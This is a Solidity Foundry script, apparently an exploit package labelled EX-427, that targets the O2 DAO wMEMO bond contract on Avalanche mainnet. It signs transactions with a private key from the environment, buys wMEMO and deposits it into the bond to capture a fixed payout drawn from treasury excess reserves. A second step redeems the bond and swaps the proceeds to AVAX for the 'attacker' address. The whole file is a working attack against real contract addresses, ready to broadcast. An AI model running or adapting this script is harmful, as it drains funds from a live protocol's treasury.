// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

// EX-427 O2 DAO wMEMO bond — guarded two-step operational script.
// NO-GO package: net profit is < $5 even at pinned low gas and negative after ETH->AVAX bridge.
// Never broadcast without explicit operator confirmation. Reads PRIVATE_KEY from env only.

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata) external view returns (uint256);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function envOr(string calldata, uint256) external view returns (uint256);
    function addr(uint256) external view returns (address);
    function deal(address who, uint256 newBalance) external;
    function warp(uint256 newTimestamp) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IWAVAX is IERC20 {
    function withdraw(uint256) external;
}

interface IRouter {
    function getAmountsIn(uint256 amountOut, address[] calldata path) external view returns (uint256[] memory);
    function swapExactAVAXForTokens(uint256 amountOutMin, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory);
    function swapExactTokensForTokens(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline)
        external
        returns (uint256[] memory);
}

interface IBond {
    function deposit(uint256 amount, uint256 maxPrice, address depositor) external returns (uint256 payout);
    function redeem(address recipient, bool stake) external returns (uint256);
    function bondPrice() external view returns (uint256);
    function payoutFor(uint256 value) external view returns (uint256);
    function bondInfo(address) external view returns (uint256 payout, uint256 pricePaid, uint32 vesting, uint32 lastTime);
    function treasury() external view returns (address);
}

interface ITreasury {
    function excessReserves() external view returns (uint256);
    function isRewardManager(address) external view returns (bool);
}

contract O2Ops {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant CHAIN_ID = 43114;
    uint256 constant VESTING = 432000;
    address constant ATTACKER_PLACEHOLDER = address(0x000000000000000000000000000000000000bEEF);
    address constant OTWO = 0xAA2439DBAd718c9329a5893A51a708C015F76346;
    address constant gOHM = 0x321E7092a180BB43555132ec53AaA65a5bF84251;
    address constant wMEMO = 0x0da67235dD5787D67955420C84ca1cEcd4E5Bb3b;
    address constant WAVAX = 0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7;
    address constant ROUTER = 0x60aE616a2155Ee3d9A68541Ba4544862310933d4;
    address constant BOND = 0x350c5aEe79679E239f670ca1A5E695C78329979b;
    address constant TREASURY = 0x10C12B7322Ac2c5a26bD9929ABc6e6b7997570ba;

    event O2Step(string action, address attacker, uint256 amount, uint256 payout, uint256 timestamp);

    function run() external {
        require(block.chainid == CHAIN_ID, "wrong chain: need Avalanche 43114");
        uint256 pk = vm.envUint("PRIVATE_KEY"); // key from env only; never written/logged
        address attacker = vm.addr(pk);
        string memory action = vm.envOr("ACTION", string("DEPOSIT"));
        uint256 simWarp = vm.envOr("SIM_WARP_TS", uint256(0));
        uint256 simFund = vm.envOr("SIM_FUND", uint256(0));
        if (simFund == 1) {
            // local simulation only; run.sh refuses SIM_FUND when BROADCAST=yes
            vm.deal(attacker, 1 ether);
        }
        if (simWarp > 0) {
            vm.warp(simWarp);
        }
        vm.startBroadcast(pk);
        if (_eq(action, "DEPOSIT")) {
            _deposit(attacker);
        } else if (_eq(action, "REDEEM")) {
            _redeem(attacker);
        } else {
            revert("ACTION must be DEPOSIT or REDEEM");
        }
        vm.stopBroadcast();
    }

    function _deposit(address attacker) internal {
        require(ITreasury(TREASURY).isRewardManager(BOND), "bond is not TreasuryV2 reward manager");
        uint256 excess = ITreasury(TREASURY).excessReserves();
        require(excess >= 851_708, "excessReserves below 851708 raw; path closed");
        require(IBond(BOND).payoutFor(212_927) == 851_708, "payoutFor changed");
        require(IBond(BOND).bondPrice() == 2500, "bond price changed");

        uint256 wmemoIn = 212_927_000_000_000; // 18-dec wMEMO -> value 212,927 raw OTWO -> payout 851,708
        address[] memory pathBuy = new address[](2);
        pathBuy[0] = WAVAX;
        pathBuy[1] = wMEMO;
        uint256 avaxCost = IRouter(ROUTER).getAmountsIn(wmemoIn, pathBuy)[0];
        require(attacker.balance >= avaxCost, "insufficient AVAX for wMEMO purchase");
        IRouter(ROUTER).swapExactAVAXForTokens{value: avaxCost}(wmemoIn, pathBuy, attacker, block.timestamp);
        uint256 wmemoBal = IERC20(wMEMO).balanceOf(attacker);
        require(wmemoBal >= wmemoIn, "wMEMO bought too little");
        IERC20(wMEMO).approve(BOND, wmemoBal);
        uint256 payout = IBond(BOND).deposit(wmemoBal, IBond(BOND).bondPrice(), attacker);
        require(payout == 851_708, "unexpected payout");
        emit O2Step("DEPOSIT", attacker, wmemoBal, payout, block.timestamp);
    }

    function _redeem(address attacker) internal {
        (uint256 payout,, uint32 vesting, uint32 lastTime) = IBond(BOND).bondInfo(attacker);
        require(payout > 0, "no bond for broadcaster");
        require(uint256(lastTime) + uint256(vesting) <= block.timestamp, "bond not vested yet (wait 5 days)");
        uint256 redeemed = IBond(BOND).redeem(attacker, false);
        require(redeemed == payout, "unexpected redeem");
        address[] memory path1 = new address[](2);
        path1[0] = OTWO;
        path1[1] = gOHM;
        IERC20(OTWO).approve(ROUTER, redeemed);
        IRouter(ROUTER).swapExactTokensForTokens(redeemed, 0, path1, attacker, block.timestamp + 1200);
        uint256 gohmBal = IERC20(gOHM).balanceOf(attacker);
        address[] memory path2 = new address[](2);
        path2[0] = gOHM;
        path2[1] = WAVAX;
        IERC20(gOHM).approve(ROUTER, gohmBal);
        IRouter(ROUTER).swapExactTokensForTokens(gohmBal, 0, path2, attacker, block.timestamp + 1200);
        uint256 wavaxBal = IERC20(WAVAX).balanceOf(attacker);
        IWAVAX(WAVAX).withdraw(wavaxBal);
        emit O2Step("REDEEM", attacker, redeemed, redeemed, block.timestamp);
    }

    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }
}
